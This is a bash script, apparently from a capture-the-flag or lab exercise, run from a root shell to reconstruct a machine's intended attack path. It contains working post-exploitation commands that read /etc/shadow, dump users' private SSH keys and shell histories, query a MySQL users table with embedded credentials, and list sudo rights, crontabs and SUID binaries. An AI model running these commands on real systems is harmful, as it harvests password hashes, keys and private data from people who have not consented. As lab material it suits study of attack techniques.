#!/bin/bash
# Run this from the ROOT shell to reverse-engineer the intended attack path

echo "=========================================="
echo "  RECON FROM ROOT — Find Intended Path"
echo "=========================================="

echo ""
echo "=== [1] Port 5000 Flask App Source ==="
find / -path "*/app.py" -o -path "*flask*" -o -path "*5000*" 2>/dev/null | grep -v proc | head -20
cat /home/auth/app.py 2>/dev/null
cat /opt/app/app.py 2>/dev/null
find / -name "*.py" -user auth 2>/dev/null
find / -name "*.py" -path "*/auth/*" 2>/dev/null

echo ""
echo "=== [2] Port 8081 Internal Service ==="
ss -tlnp | grep -E "8081|5000|80"
curl -s http://127.0.0.1:8081/ 2>/dev/null

echo ""
echo "=== [3] Caddy Config (reverse proxy?) ==="
cat /etc/caddy/Caddyfile 2>/dev/null
find / -name "Caddyfile" 2>/dev/null

echo ""
echo "=== [4] MySQL — Dump users table ==="
mysql -u productionDBUser -p'productionDBPassword0!' -h 127.0.0.1 production -e 'SHOW TABLES;' 2>/dev/null
mysql -u productionDBUser -p'productionDBPassword0!' -h 127.0.0.1 production -e 'SELECT * FROM users;' 2>/dev/null

echo ""
echo "=== [5] All user passwords / SSH keys ==="
cat /etc/shadow
for u in james auth ava ubuntu; do
  echo "--- $u ---"
  ls -la /home/$u/ 2>/dev/null
  ls -la /home/$u/.ssh/ 2>/dev/null
  cat /home/$u/.ssh/id_rsa 2>/dev/null
  cat /home/$u/.ssh/authorized_keys 2>/dev/null
done

echo ""
echo "=== [6] Git repos ==="
find / -name ".git" -type d 2>/dev/null
for d in $(find / -name ".git" -type d 2>/dev/null); do
  echo "--- $d ---"
  ls -la $d/../
  ls -la $d/hooks/
  cat $d/hooks/post-merge 2>/dev/null
  git -C $(dirname $d) log --oneline -5 2>/dev/null
  git -C $(dirname $d) remote -v 2>/dev/null
done

echo ""
echo "=== [7] Sudo permissions per user ==="
for u in james auth ava ubuntu www-data; do
  echo "--- sudo -l for $u ---"
  sudo -u $u sudo -l 2>/dev/null
done

echo ""
echo "=== [8] Crontabs ==="
cat /etc/crontab
ls -la /etc/cron.d/ /etc/cron.daily/ 2>/dev/null
for u in james auth ava ubuntu root; do
  echo "--- crontab $u ---"
  crontab -u $u -l 2>/dev/null
done

echo ""
echo "=== [9] Bash history ==="
for u in james auth ava ubuntu; do
  echo "--- $u history ---"
  cat /home/$u/.bash_history 2>/dev/null
  cat /home/$u/.local/share/fish/fish_history 2>/dev/null
done

echo ""
echo "=== [10] SUID / interesting binaries ==="
find / -perm -4000 -type f 2>/dev/null

echo ""
echo "=== Done — paste output back ==="
